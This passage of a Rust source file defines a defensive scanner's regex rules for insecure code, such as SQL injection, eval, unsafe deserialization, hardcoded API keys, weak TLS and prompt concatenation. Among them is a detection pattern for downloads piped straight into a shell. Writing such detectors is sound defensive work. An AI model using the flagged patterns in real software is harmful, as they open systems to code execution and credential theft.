//! The dangerous-code scanner ported from skills/builtin/redhat/scripts/scan_patterns.py: the passive
//! grep for the vulnerability and backdoor classes a cheap model leaves behind (string-built SQL,
//! eval/exec, pickle, innerHTML, hardcoded secrets, verify=False, wide CORS, weak JWT, ...). Same rules,
//! same findings as the Python reference; this is the fast in-process path the harness runs on the code
//! it writes, so a generated app is scanned before it is called done. A hit is a lead, not a verdict.
//!
//! The `regex` crate is linear-time (no catastrophic backtracking), so the five rules the Python version
//! writes with look-around are matched here as a base pattern plus a small hand check that reproduces the
//! look-around exactly.

use regex::Regex;
use std::collections::BTreeMap;
use std::path::Path;
use std::sync::OnceLock;

/// Severities, worst first; the index is the sort rank.
pub const SEVERITIES: [&str; 4] = ["critical", "high", "medium", "low"];

fn rank(sev: &str) -> usize {
    SEVERITIES.iter().position(|s| *s == sev).unwrap_or(SEVERITIES.len())
}

const MAX_FILE_BYTES: u64 = 2_000_000;
const MAX_LINE_CHARS: usize = 2_000;

const SKIP_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    ".venv",
    "venv",
    "env",
    "__pycache__",
    "dist",
    "build",
    "vendor",
    ".next",
    ".nuxt",
    "out",
    "coverage",
    ".cache",
    "site-packages",
    "bower_components",
    ".tox",
    "migrations",
];
// A file with no extension but one of these names is scanned (its pseudo-suffix is the name itself).
const SPECIAL_NAMES: &[&str] = &["Dockerfile", "Containerfile"];
const CODE_EXTS: &[&str] = &[
    ".py",
    ".js",
    ".mjs",
    ".cjs",
    ".ts",
    ".tsx",
    ".jsx",
    ".vue",
    ".php",
    ".rb",
    ".go",
    ".java",
    ".html",
    ".htm",
    ".ejs",
    ".erb",
    ".twig",
    ".tpl",
    ".blade",
    ".svelte",
    ".astro",
    ".env",
    ".yml",
    ".yaml",
    ".json",
    ".ini",
    ".conf",
    ".cfg",
    ".toml",
    ".sh",
    ".sql",
    // more languages the harness builds in, so the scan is not web-only
    ".cs",
    ".rs",
    ".c",
    ".cc",
    ".cpp",
    ".cxx",
    ".h",
    ".hpp",
    ".hh",
    ".kt",
    ".kts",
    ".swift",
    ".scala",
    ".dart",
    ".ex",
    ".exs",
    ".pl",
    ".pm",
    ".rake",
    ".tf",
    ".tfvars",
    "Dockerfile",
    "Containerfile",
];

// Extension groups, as in the Python reference.
const PY: &[&str] = &[".py"];
const JS: &[&str] = &[".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".vue", ".svelte", ".astro"];
const PHP: &[&str] = &[".php", ".blade"];
const WEB: &[&str] = &[
    ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".vue", ".svelte", ".astro", ".html", ".htm", ".ejs", ".erb",
    ".twig", ".tpl",
];
const PY_JS: &[&str] = &[".py", ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".vue", ".svelte", ".astro"];
const GO: &[&str] = &[".go"];
const RUBY: &[&str] = &[".rb", ".erb", ".rake"];
const JAVA: &[&str] = &[".java"];
const CSHARP: &[&str] = &[".cs"];
const RUSTLANG: &[&str] = &[".rs"];
const CFAM: &[&str] = &[".c", ".cc", ".cpp", ".cxx", ".h", ".hpp", ".hh"];
const TF: &[&str] = &[".tf", ".tfvars"];
const YAMLX: &[&str] = &[".yml", ".yaml"];
const DOCKER: &[&str] = &["Dockerfile", "Containerfile"];
const PY_JS_PHP: &[&str] =
    &[".py", ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".vue", ".svelte", ".astro", ".php", ".blade"];
const MAGIC_EXTS: &[&str] = &[
    ".py", ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".vue", ".svelte", ".astro", ".php", ".blade", ".go", ".rb",
    ".erb", ".rake", ".java", ".cs",
];

/// One scanner finding, the shape the Python reference emits.
#[derive(Clone, Debug, PartialEq)]
pub struct Finding {
    pub severity: &'static str,
    pub class: &'static str,
    pub rule: &'static str,
    pub file: String,
    pub line: usize,
    pub code: String,
    pub note: &'static str,
}

/// How a rule decides a line is a hit. The look-around rules carry a hand check.
enum Test {
    /// The pattern matches anywhere.
    Plain(Regex),
    /// A hardcoded-secret rule: group 1 is the value, dropped when it reads like a placeholder.
    Secret(Regex),
    /// `(?<![\w.])base`: a match whose char just before is not a word char or a dot.
    NotPrecededByWord(Regex),
    /// Two patterns that must both match (the Python rule written with two look-aheads).
    Both(Regex, Regex),
    /// `base(?![^delim]*needle)`: a match not followed, before the delimiter, by the needle.
    NotFollowedBefore(Regex, &'static str, char),
}

struct Rule {
    rid: &'static str,
    cls: &'static str,
    severity: &'static str,
    note: &'static str,
    exts: Option<&'static [&'static str]>,
    test: Test,
}

fn ci(pattern: &str) -> Regex {
    Regex::new(&format!("(?i){pattern}")).expect("rule regex")
}

fn cs(pattern: &str) -> Regex {
    Regex::new(pattern).expect("rule regex")
}

fn placeholder() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        ci(r#"env|process\.|getenv|os\.environ|import\.meta|\{\{|\$\{|<[%A-Za-z]|your[-_]|example|changeme|placeholder|redacted|dummy|sample|xxxx|\*\*\*|\.\.\.|^(?:none|null|true|false|test|secret|password)$"#)
    })
}

fn rules() -> &'static [Rule] {
    static RULES: OnceLock<Vec<Rule>> = OnceLock::new();
    RULES.get_or_init(build_rules)
}

fn build_rules() -> Vec<Rule> {
    let plain =
        |rid, cls, severity, note, exts, re: Regex| Rule { rid, cls, severity, note, exts, test: Test::Plain(re) };
    vec![
        // ── secrets & crypto ──────────────────────────────────────────────────
        Rule {
            rid: "secret-hardcoded",
            cls: "Hardcoded secret",
            severity: "high",
            note: "A credential in source. Move it to the environment and rotate it.",
            exts: None,
            test: Test::Secret(ci(
                r#"(?:api[_-]?key|secret[_-]?key|secret|password|passwd|pwd|token|access[_-]?key|private[_-]?key|client[_-]?secret|auth)\s*[:=]\s*["']([^"']{6,})["']"#,
            )),
        },
        plain(
            "secret-aws",
            "Hardcoded AWS key",
            "critical",
            "An AWS access key id. Rotate it now and read it from the environment.",
            None,
            cs(r"AKIA[0-9A-Z]{16}"),
        ),
        plain(
            "secret-privkey",
            "Private key in repo",
            "critical",
            "A private key committed to the tree. Remove, rotate, and gitignore it.",
            None,
            cs(r"-----BEGIN (?:RSA |EC |OPENSSH |DSA |PGP )?PRIVATE KEY-----"),
        ),
        plain(
            "weak-hash",
            "Weak hash for secrets",
            "medium",
            "MD5/SHA1 is broken for passwords or signatures. Use argon2/bcrypt (passwords) or SHA-256+ (integrity).",
            None,
            ci(r"\b(?:hashlib\.)?(?:md5|sha1)\s*\("),
        ),
        plain(
            "jwt-alg-none",
            "JWT alg none",
            "high",
            "JWT with alg=none accepts unsigned tokens: anyone forges any identity.",
            None,
            ci(r#"["']?alg["']?\s*[:=]\s*["']none["']"#),
        ),
        plain(
            "verify-false",
            "Verification disabled",
            "high",
            "verify=False disables TLS checks (requests) or signature checks (jwt). Remove it.",
            None,
            ci(r"verify\s*=\s*False"),
        ),
        plain(
            "tls-reject-off",
            "TLS check off (Node)",
            "high",
            "rejectUnauthorized:false turns off TLS validation. Remove it.",
            None,
            ci(r"rejectUnauthorized\s*:\s*false"),
        ),
        plain(
            "debug-on",
            "Debug mode on",
            "high",
            "Django DEBUG=True leaks settings and stack traces; Flask debug=True exposes an RCE console. Off in production.",
            None,
            ci(r"(?:DEBUG\s*=\s*True|debug\s*[:=]\s*True)"),
        ),
        // ── SQL injection ──────────────────────────────────────────────────────
        plain(
            "sql-fstring",
            "SQL built with f-string",
            "high",
            "User data interpolated straight into SQL. Use parameterised queries (placeholders + params).",
            Some(PY_JS),
            ci(
                r#"(?:execute|executemany|exec|query|raw|prepare)\s*\(\s*f["'][^"']*\b(?:select|insert|update|delete|where|from|values)\b"#,
            ),
        ),
        Rule {
            rid: "sql-concat",
            cls: "SQL built by concatenation",
            severity: "high",
            note: "SQL glued to a variable with +. Use parameters, never string building.",
            exts: None,
            test: Test::Both(ci(r"\b(?:select|insert|update|delete)\b"), ci(r#"["']\s*\+\s*\w|\w\s*\+\s*["']"#)),
        },
        plain(
            "sql-percent",
            "SQL built with % formatting",
            "high",
            "Old-style %-formatted SQL. Pass values as query parameters instead.",
            None,
            ci(r#"["'][^"']*\b(?:select|insert|update|delete)\b[^"']*%[sd]?[^"']*["']\s*%"#),
        ),
        plain(
            "sql-template",
            "SQL in a template literal",
            "high",
            "A ${...} inside a SQL template literal is injection. Use the driver's $1/? placeholders.",
            Some(JS),
            ci(r"(?:query|execute|raw)\s*\(\s*`[^`]*\$\{[^}]*\}[^`]*`"),
        ),
        // ── command / code execution ───────────────────────────────────────────
        plain(
            "os-system",
            "os.system",
            "critical",
            "os.system runs a shell. If any part is user data it is command injection. Use subprocess with a list and no shell.",
            Some(PY),
            ci(r"\bos\.system\s*\("),
        ),
        plain(
            "shell-true",
            "subprocess shell=True",
            "high",
            "shell=True with any user data is command injection. Pass an argument list and drop shell=True.",
            Some(PY),
            ci(r"shell\s*=\s*True"),
        ),
        plain(
            "node-exec",
            "child_process.exec",
            "high",
            "exec runs a shell string. Use execFile/spawn with an args array for untrusted input.",
            Some(JS),
            ci(r"child_process\.(?:exec|execSync)\s*\("),
        ),
        plain(
            "php-shell",
            "PHP shell execution",
            "critical",
            "Running a shell with request data is command injection. Avoid, or escapeshellarg every argument.",
            Some(PHP),
            ci(r"\b(?:shell_exec|passthru|proc_open|popen)\s*\("),
        ),
        Rule {
            rid: "eval",
            cls: "eval()",
            severity: "critical",
            note: "eval on anything a user can influence is remote code execution. Remove it; parse data instead.",
            exts: None,
            test: Test::NotPrecededByWord(ci(r"eval\s*\(")),
        },
        plain(
            "new-function",
            "new Function()",
            "high",
            "new Function(str) is eval by another name. Remove it.",
            Some(JS),
            ci(r"\bnew\s+Function\s*\("),
        ),
        Rule {
            rid: "py-exec",
            cls: "exec()",
            severity: "high",
            note: "exec runs arbitrary code. Never build it from input.",
            exts: Some(PY),
            test: Test::NotPrecededByWord(ci(r"exec\s*\(")),
        },
        // ── deserialization ────────────────────────────────────────────────────
        plain(
            "pickle",
            "pickle.load(s)",
            "critical",
            "Unpickling attacker data is RCE. Use JSON, or sign the data and verify before loading.",
            Some(PY),
            ci(r"\b(?:pickle|cPickle)\.loads?\s*\("),
        ),
        Rule {
            rid: "yaml-load",
            cls: "yaml.load without SafeLoader",
            severity: "high",
            note: "yaml.load builds arbitrary objects. Use yaml.safe_load.",
            exts: Some(PY),
            test: Test::NotFollowedBefore(ci(r"yaml\.load\s*\("), "safe", ')'),
        },
        plain(
            "marshal",
            "marshal.load(s)",
            "high",
            "marshal on untrusted bytes is unsafe. Use a data format.",
            Some(PY),
            ci(r"\bmarshal\.loads?\s*\("),
        ),
        plain(
            "php-unserialize",
            "unserialize()",
            "high",
            "unserialize on request data enables object-injection chains. Use json_decode.",
            Some(PHP),
            ci(r"\bunserialize\s*\("),
        ),
        plain(
            "node-deserialize",
            "node-serialize/vm",
            "critical",
            "These run code from serialized input. Remove them.",
            Some(JS),
            ci(r"node-serialize|vm\.runInNewContext"),
        ),
        // ── XSS / output encoding ──────────────────────────────────────────────
        plain(
            "inner-html",
            "innerHTML sink",
            "high",
            "Assigning HTML from a variable is XSS. Use textContent, or sanitise with DOMPurify first.",
            Some(JS),
            ci(r"\.innerHTML\s*=|\.outerHTML\s*=|insertAdjacentHTML\s*\("),
        ),
        plain(
            "react-danger",
            "dangerouslySetInnerHTML",
            "high",
            "Only with sanitised HTML. Prefer rendering text.",
            Some(JS),
            ci(r"dangerouslySetInnerHTML"),
        ),
        plain(
            "vue-html",
            "v-html",
            "high",
            "v-html renders raw HTML. Sanitise or avoid for anything user-supplied.",
            Some(WEB),
            ci(r"\bv-html\b"),
        ),
        plain(
            "doc-write",
            "document.write",
            "medium",
            "document.write with input is XSS and blocks the parser. Build nodes instead.",
            Some(JS),
            ci(r"document\.write(?:ln)?\s*\("),
        ),
        plain(
            "jinja-safe",
            "Jinja |safe / autoescape off",
            "medium",
            "|safe and autoescape off disable HTML escaping. Only on content you produced and trust.",
            Some(&[
                ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".vue", ".svelte", ".astro", ".html", ".htm", ".ejs",
                ".erb", ".twig", ".tpl", ".py",
            ]),
            ci(r"\|\s*safe\b|autoescape\s*[:=]\s*(?:False|false|off)"),
        ),
        plain(
            "django-mark-safe",
            "mark_safe",
            "medium",
            "mark_safe tells the template not to escape. Never wrap user input in it.",
            Some(PY),
            ci(r"\bmark_safe\s*\("),
        ),
        plain(
            "blade-raw",
            "Blade {!! !!}",
            "medium",
            "{!! !!} prints unescaped. Use {{ }} for anything user-supplied.",
            Some(&[".php", ".blade"]),
            ci(r"\{!!"),
        ),
        plain(
            "jquery-html",
            "jQuery .html(var)",
            "medium",
            "$(x).html(variable) is an XSS sink. Use .text() or sanitise.",
            Some(JS),
            ci(r"\.html\s*\(\s*[A-Za-z_$][\w$]*\s*\)"),
        ),
        // ── path traversal / file access ───────────────────────────────────────
        plain(
            "sendfile-var",
            "File served from request",
            "high",
            "A file path from the request without a jail is path traversal (../../etc/passwd). Resolve and confirm it stays inside the allowed root.",
            None,
            ci(
                r"(?:send_file|sendFile|res\.sendFile|readFile(?:Sync)?|file_get_contents)\s*\([^)]*\b(?:req|request|params|query|body|input|_GET|_POST|_REQUEST)\b",
            ),
        ),
        plain(
            "open-request",
            "open() on request data",
            "medium",
            "Opening a path built from input can escape the directory. Validate against an allowlist or a jailed base path.",
            Some(PY),
            ci(r"\bopen\s*\([^)]*\b(?:request|params|query|body)\b"),
        ),
        // ── SSRF ───────────────────────────────────────────────────────────────
        plain(
            "ssrf",
            "Outbound request to a user URL",
            "medium",
            "Fetching a URL the user controls is SSRF (reaches cloud metadata, internal services). Allowlist hosts; block private IPs and redirects.",
            None,
            ci(
                r"(?:requests\.(?:get|post|put|request)|urllib\.request\.urlopen|axios\.(?:get|post)|fetch)\s*\([^)]*\b(?:req|request|params|query|body|url|target|host|endpoint)\b",
            ),
        ),
        // ── CORS / CSRF / cookies ──────────────────────────────────────────────
        plain(
            "cors-wildcard",
            "CORS allow-origin *",
            "high",
            "Origin * (especially with credentials) lets any site call the API as the user. Use an allowlist.",
            None,
            ci(r#"access-control-allow-origin["']?\s*[:,]\s*["']?\*"#),
        ),
        plain(
            "cors-open",
            "CORS wide open",
            "medium",
            "A default-open CORS config trusts every origin. Pass an explicit origin allowlist.",
            None,
            ci(r"CORS\s*\(\s*app\s*\)|cors\s*\(\s*\)|origin\s*:\s*true"),
        ),
        plain(
            "csrf-off",
            "CSRF disabled",
            "high",
            "A state-changing route without CSRF protection can be triggered from another site. Keep CSRF on for cookie-auth forms.",
            None,
            ci(
                r"@csrf_exempt|csrf\s*[:=]\s*(?:False|false|0|off)|WTF_CSRF_ENABLED\s*=\s*False|csrfProtection\s*:\s*false",
            ),
        ),
        plain(
            "cookie-insecure",
            "Insecure cookie flags",
            "medium",
            "Session cookies need HttpOnly, Secure, and SameSite=Lax/Strict.",
            None,
            ci(r#"httponly\s*[:=]\s*(?:False|false)|secure\s*[:=]\s*(?:False|false)|samesite\s*[:=]\s*["']?none"#),
        ),
        // ── randomness / exposure ──────────────────────────────────────────────
        plain(
            "weak-random",
            "Weak RNG",
            "medium",
            "Only a concern for tokens/passwords/OTP. For those use secrets (Python) or crypto.randomBytes (Node), not a PRNG.",
            None,
            ci(r"\bMath\.random\s*\(|\brandom\.(?:random|randint|choice|randrange)\s*\("),
        ),
        plain(
            "bind-all",
            "Server bound to 0.0.0.0",
            "low",
            "Binding to all interfaces exposes the app on the network. Intentional for a server, a mistake for a dev box.",
            None,
            ci(r"0\.0\.0\.0"),
        ),
        // ── modern attacker surface: AI apps, token stealers, bot farms ────────
        plain(
            "openai-key",
            "OpenAI API key in source",
            "critical",
            "OpenAI key committed. Rotate immediately; store in the environment; never ship to the browser.",
            None,
            cs(r"sk-[A-Za-z0-9]{32,}"),
        ),
        plain(
            "anthropic-key",
            "Anthropic API key in source",
            "critical",
            "Anthropic key committed. Rotate immediately.",
            None,
            cs(r"sk-ant-[A-Za-z0-9\-_]{20,}"),
        ),
        plain(
            "google-api-key",
            "Google API key in source",
            "high",
            "Google API key in the tree. Restrict by referrer/IP, rotate, move to the environment.",
            None,
            cs(r"AIza[0-9A-Za-z_\-]{35}"),
        ),
        plain(
            "stripe-live",
            "Stripe live key in source",
            "critical",
            "Stripe secret key in the tree. Rotate in the Stripe dashboard.",
            None,
            cs(r"sk_live_[0-9a-zA-Z]{24,}"),
        ),
        plain(
            "github-pat",
            "GitHub token in source",
            "high",
            "GitHub PAT in the tree. Revoke it in GitHub settings.",
            None,
            cs(r"ghp_[0-9A-Za-z]{36}|github_pat_[0-9A-Za-z_]{40,}"),
        ),
        plain(
            "slack-token",
            "Slack token in source",
            "high",
            "Slack token in the tree. Rotate it.",
            None,
            cs(r"xox[baprs]-[0-9A-Za-z\-]{10,}"),
        ),
        plain(
            "prompt-concat-py",
            "System prompt built from input",
            "high",
            "Concatenating user text into the system prompt is prompt injection. Keep untrusted text strictly as data; never splice it into the system message.",
            Some(PY),
            ci(
                r#"(?:system_?prompt|system_?message|instructions)\s*[+=]\s*["'][^"']*["']\s*\+\s*\w|f["'][^"']*\{(?:user|input|query|message|request|params|body)[^}]*\}[^"']*(?:system|instructions)"#,
            ),
        ),
        plain(
            "prompt-concat-js",
            "System prompt built from input (JS)",
            "high",
            "User input interpolated into the system prompt. Keep it as data, not instructions.",
            Some(JS),
            ci(r"(?:systemPrompt|systemMessage|instructions)\s*[+=]\s*`[^`]*\$\{(?:user|input|query|message|req)"),
        ),
        plain(
            "proto-pollution-lodash",
            "lodash.merge on request",
            "high",
            "lodash.merge with attacker-controlled keys enables prototype pollution. Upgrade lodash and reject __proto__ keys.",
            Some(JS),
            ci(r"(?:_|lodash)\.(?:merge|mergeWith|defaultsDeep|set)\s*\([^)]*\b(?:req\.body|req\.query|request)\b"),
        ),
        plain(
            "proto-pollution-assign",
            "Object.assign on request body",
            "medium",
            "Spreading a request body into an object can plant __proto__. Reject __proto__/constructor keys.",
            Some(JS),
            ci(r"Object\.assign\s*\(\s*\{\}\s*,\s*(?:req\.body|req\.query)\b"),
        ),
        plain(
            "flask-run-debug",
            "Flask app.run(debug=True)",
            "critical",
            "Flask debug=True exposes an RCE console (Werkzeug debugger). Off in anything reachable.",
            Some(PY),
            ci(r"\.run\s*\([^)]*debug\s*=\s*True"),
        ),
        plain(
            "django-default-secret",
            "Django default SECRET_KEY",
            "critical",
            "SECRET_KEY still the Django scaffold default. Rotate immediately.",
            Some(PY),
            ci(r#"SECRET_KEY\s*=\s*["']django-insecure"#),
        ),
        plain(
            "laravel-default-key",
            "Laravel default APP_KEY",
            "critical",
            "Laravel APP_KEY is the scaffold placeholder. Run php artisan key:generate.",
            Some(&[".env"]),
            ci(r"APP_KEY\s*=\s*(?:base64:ChangeMe|SomeRandomString)"),
        ),
        // env-debug-true: MULTILINE anchors, applied per line, so ^ and $ bind to the line.
        Rule {
            rid: "env-debug-true",
            cls: "APP_DEBUG=true in .env",
            severity: "high",
            note: "Debug on in the env. Set to false before anything reaches the internet.",
            exts: Some(&[".env"]),
            test: Test::Plain(cs(r"^\s*(?:APP_DEBUG|DEBUG)\s*=\s*(?:true|True|1)\s*$")),
        },
        plain(
            "graphql-introspection",
            "GraphQL introspection left on",
            "medium",
            "Introspection on in production hands attackers the full schema. Disable in prod.",
            Some(JS),
            ci(r"introspection\s*:\s*true"),
        ),
        plain(
            "cors-reflect-origin",
            "CORS reflecting request origin",
            "high",
            "A dynamic CORS origin that echoes the request is as bad as * with credentials. Allowlist origins explicitly.",
            Some(JS),
            ci(r"origin\s*:\s*(?:true|function|\(req[^)]*\)\s*=>)"),
        ),
        plain(
            "insecure-random-token",
            "Token from Math.random/random",
            "medium",
            "Security tokens from a weak PRNG are predictable. Use crypto.randomBytes / secrets.",
            None,
            ci(r"(?:token|otp|reset|session)[^=\n]*=\s*(?:Math\.random|random\.(?:randint|random))\s*\("),
        ),
        plain(
            "subprocess-run-shell",
            "subprocess.run with shell string",
            "high",
            "subprocess.run with an interpolated shell string is command injection. Use an argument list.",
            Some(PY),
            ci(r#"subprocess\.run\s*\(\s*["'][^"']*\$\{?|subprocess\.run\s*\(\s*f["']"#),
        ),
        plain(
            "nosql-injection",
            "NoSQL query from body",
            "high",
            "Passing a raw request object to a Mongo query lets {$gt: ''} skip auth. Cast and validate types first.",
            Some(JS),
            ci(r"(?:findOne|find|update|delete)\s*\(\s*(?:req\.body|req\.query)\b"),
        ),
        plain(
            "xxe-default",
            "XML parser without DTD guard",
            "high",
            "Lead: confirm external entities are off (resolve_entities=False / FEATURE_SECURE_PROCESSING).",
            Some(&[".py", ".java"]),
            ci(r"etree\.fromstring\s*\(|XMLParser\s*\(|new\s+DocumentBuilder"),
        ),
        plain(
            "open-sink-eval",
            "setTimeout/setInterval with string",
            "high",
            "setTimeout/setInterval with a string argument is eval. Pass a function.",
            Some(JS),
            ci(r#"set(?:Timeout|Interval)\s*\(\s*["'`][^"'`]+["'`]\s*,"#),
        ),
        plain(
            "insecure-http",
            "http:// fetch for sensitive data",
            "low",
            "Plain-HTTP outbound call. Use https:// and TLS verification.",
            Some(PY_JS),
            ci(r#"(?:requests\.(?:get|post)|fetch|axios\.(?:get|post))\s*\(\s*["']http://"#),
        ),
        plain(
            "hardcoded-ip-allow",
            "Hardcoded IP allowlist in code",
            "low",
            "Allowlisting by IP in code is brittle. Move to config; verify X-Forwarded-For only behind a trusted proxy.",
            None,
            ci(r#"(?:allow(?:ed)?_ips|whitelist|allowlist)\s*[:=]\s*\[["']\d+\.\d+\.\d+\.\d+"#),
        ),
        Rule {
            rid: "cookie-samesite-none",
            cls: "SameSite=None without Secure",
            severity: "medium",
            note: "SameSite=None requires Secure. Otherwise the cookie is dropped or exposed.",
            exts: None,
            test: Test::NotFollowedBefore(ci(r#"samesite\s*[:=]\s*["']?none"#), "secure", ';'),
        },
        plain(
            "hs256-static-secret",
            "JWT HS256 with literal secret",
            "high",
            "An HS256 JWT signed with a literal/common secret is forgeable. Load a long random secret from env; rotate.",
            None,
            ci(r#"(?:HS256|sign).*["'](?:secret|mysecret|password|changeme|jwtsecret|key)["']"#),
        ),
        // ── Go ──────────────────────────────────────────────────────────────
        plain(
            "go-exec-shell",
            "Go exec a shell",
            "high",
            "exec.Command with a shell runs a command string: injection if any part is user data. Pass the program and args directly.",
            Some(GO),
            ci(r#"exec\.Command(?:Context)?\s*\(\s*(?:\w+\s*,\s*)?["'](?:sh|bash|/bin/sh|/bin/bash|cmd|powershell)\b"#),
        ),
        plain(
            "go-sql-sprintf",
            "Go SQL built with Sprintf",
            "high",
            "A query assembled with fmt.Sprintf interpolates data into SQL. Use placeholders ($1, ?) and args.",
            Some(GO),
            ci(r"(?:Query|QueryRow|Exec|QueryContext|ExecContext)\s*\([^)]*fmt\.Sprintf\s*\("),
        ),
        plain(
            "go-tls-insecure",
            "Go TLS verification off",
            "high",
            "InsecureSkipVerify:true accepts any TLS certificate. Remove it.",
            Some(GO),
            ci(r"InsecureSkipVerify\s*:\s*true"),
        ),
        plain(
            "go-weak-hash",
            "Go weak hash",
            "medium",
            "MD5/SHA1 is broken for passwords or signatures. Use bcrypt/argon2 (passwords) or sha256+ (integrity).",
            Some(GO),
            ci(r"\b(?:md5|sha1)\.(?:New|Sum)\s*\("),
        ),
        plain(
            "go-template-html",
            "Go template.HTML",
            "medium",
            "template.HTML marks a string as safe HTML, skipping escaping. Never wrap user data in it.",
            Some(GO),
            ci(r"\btemplate\.HTML\s*\("),
        ),
        // ── Ruby / Rails ──────────────────────────────────────────────────────
        plain(
            "ruby-shell",
            "Ruby shell execution",
            "high",
            "Backticks, %x, or system() with string interpolation run a shell. Use an argument array.",
            Some(RUBY),
            ci(r#"%x[\(\[{!/]|`[^`]*#\{|(?:^|[^.\w])system\s*\(\s*["'][^"']*#\{"#),
        ),
        plain(
            "ruby-yaml-load",
            "Ruby YAML.load",
            "high",
            "YAML.load can build arbitrary objects (deserialization RCE). Use YAML.safe_load.",
            Some(RUBY),
            ci(r"\bYAML\.load\s*\("),
        ),
        plain(
            "ruby-marshal",
            "Ruby Marshal.load",
            "high",
            "Marshal.load on untrusted bytes is RCE. Use JSON.",
            Some(RUBY),
            ci(r"\bMarshal\.load\s*\("),
        ),
        plain(
            "ruby-html-safe",
            "Rails html_safe / raw",
            "medium",
            "html_safe and raw() skip HTML escaping. Never wrap user content in them.",
            Some(RUBY),
            ci(r"\.html_safe\b|\braw\s*\("),
        ),
        plain(
            "ruby-send-params",
            "Ruby send() on params",
            "high",
            "Calling send() with a user-chosen method name lets a request invoke any method. Allowlist the names.",
            Some(RUBY),
            ci(r"\.(?:send|public_send)\s*\(\s*params\b"),
        ),
        plain(
            "ruby-constantize",
            "Ruby constantize",
            "medium",
            "constantize/const_get from input can instantiate arbitrary classes. Map to an allowlist.",
            Some(RUBY),
            ci(r"\.constantize\b|\.const_get\s*\("),
        ),
        // ── Java ──────────────────────────────────────────────────────────────
        plain(
            "java-exec",
            "Java Runtime.exec / ProcessBuilder",
            "high",
            "Running a command string with request data is command injection. Pass an argument list and validate input.",
            Some(JAVA),
            ci(r"Runtime\.getRuntime\(\)\s*\.\s*exec\s*\(|new\s+ProcessBuilder\s*\("),
        ),
        plain(
            "java-deserialize",
            "Java native deserialization",
            "critical",
            "Deserializing untrusted bytes with ObjectInputStream is RCE. Use a data format (JSON) or a safe allowlist filter.",
            Some(JAVA),
            ci(r"new\s+ObjectInputStream\s*\(|\.readObject\s*\(\s*\)"),
        ),
        plain(
            "java-weak-hash",
            "Java weak hash",
            "medium",
            "MD5/SHA1 is broken. Use SHA-256+ for integrity, bcrypt/argon2 for passwords.",
            Some(JAVA),
            ci(r#"MessageDigest\.getInstance\s*\(\s*["'](?:MD5|SHA-?1)["']"#),
        ),
        plain(
            "java-trust-all",
            "Java trusts all certificates",
            "high",
            "A TrustManager that accepts every certificate disables TLS. Remove it.",
            Some(JAVA),
            ci(r"TrustAllCerts|trustAllCerts|checkServerTrusted\s*\([^)]*\)\s*(?:throws\s+\w+\s*)?\{\s*\}"),
        ),
        plain(
            "java-spring-cors-star",
            "Spring CORS origin *",
            "high",
            "Origin * with Spring lets any site call the API. Allowlist origins explicitly.",
            Some(JAVA),
            ci(r#"@CrossOrigin\s*\(\s*(?:origins\s*=\s*)?["']\*["']|allowedOrigins\s*\(\s*["']\*["']"#),
        ),
        // ── C# / .NET ─────────────────────────────────────────────────────────
        plain(
            "csharp-sql",
            "C# SQL built from strings",
            "high",
            "SqlCommand built by interpolation/concatenation is injection. Use parameters (cmd.Parameters.Add).",
            Some(CSHARP),
            ci(r#"new\s+SqlCommand\s*\(\s*(?:\$"|"[^"]*"\s*\+)"#),
        ),
        plain(
            "csharp-process",
            "C# Process.Start",
            "high",
            "Process.Start with request data is command injection. Use ProcessStartInfo with an argument list.",
            Some(CSHARP),
            ci(r"\bProcess\.Start\s*\("),
        ),
        plain(
            "csharp-deserialize",
            "C# unsafe deserializer",
            "critical",
            "These .NET deserializers run code from attacker data (RCE). Use System.Text.Json.",
            Some(CSHARP),
            ci(r"\b(?:BinaryFormatter|LosFormatter|NetDataContractSerializer|ObjectStateFormatter|SoapFormatter)\b"),
        ),
        plain(
            "csharp-weak-rand",
            "C# System.Random for a secret",
            "medium",
            "System.Random is predictable. Use RandomNumberGenerator for tokens.",
            Some(CSHARP),
            ci(r"(?:token|otp|reset|session|password|key)[^=\n]*=\s*new\s+Random\s*\("),
        ),
        plain(
            "csharp-tls-accept-all",
            "C# accepts all TLS certs",
            "high",
            "A certificate callback that returns true accepts any TLS certificate. Remove it.",
            Some(CSHARP),
            ci(r"ServerCertificateValidationCallback\s*(?:\+?=)|CertificateValidationCallback\s*=\s*delegate"),
        ),
        // ── Rust ──────────────────────────────────────────────────────────────
        plain(
            "rust-cmd-shell",
            "Rust Command spawns a shell",
            "high",
            "Running a shell with interpolated input is command injection. Pass the program and args directly.",
            Some(RUSTLANG),
            ci(r#"Command::new\s*\(\s*["'](?:sh|bash|/bin/sh|/bin/bash|cmd|powershell)["']"#),
        ),
        plain(
            "rust-sql-format",
            "Rust SQL built with format!",
            "high",
            "A query built with format! interpolates into SQL. Use the driver's bind parameters.",
            Some(RUSTLANG),
            ci(r"(?:query|execute)\s*\(\s*&?format!\s*\("),
        ),
        // ── C / C++ ───────────────────────────────────────────────────────────
        plain(
            "c-unsafe-str",
            "Unsafe C string function",
            "high",
            "These write without a length bound: buffer overflow. Use the n-variants (strncpy, snprintf) or safer APIs.",
            Some(CFAM),
            ci(r"\b(?:strcpy|strcat|gets|sprintf|vsprintf|scanf|stpcpy)\s*\("),
        ),
        plain(
            "c-system",
            "C system/popen",
            "high",
            "Running a shell with input is command injection. Use execve with a fixed path and argument array.",
            Some(CFAM),
            ci(r"\b(?:system|popen|execlp|execvp)\s*\("),
        ),
        // ── Dockerfile ────────────────────────────────────────────────────────
        plain(
            "docker-pipe-sh",
            "Dockerfile pipes a download to a shell",
            "high",
            "Piping a fetched script straight into a shell runs unverified code at build time. Download, check a hash, then run.",
            Some(DOCKER),
            ci(r"(?:curl|wget)\b[^|]*\|\s*(?:sudo\s+)?(?:bash|sh)\b"),
        ),
        plain(
            "docker-from-latest",
            "Dockerfile FROM :latest / untagged",
            "low",
            "An unpinned base image is not reproducible and can change under you. Pin a digest.",
            Some(DOCKER),
            ci(r"^\s*FROM\s+\S+:latest\b"),
        ),
        plain(
            "docker-add-remote",
            "Dockerfile ADD from a URL",
            "medium",
            "ADD from a URL fetches unverified content. Use curl/wget with a checked hash, or COPY a vendored file.",
            Some(DOCKER),
            ci(r"^\s*ADD\s+https?://"),
        ),
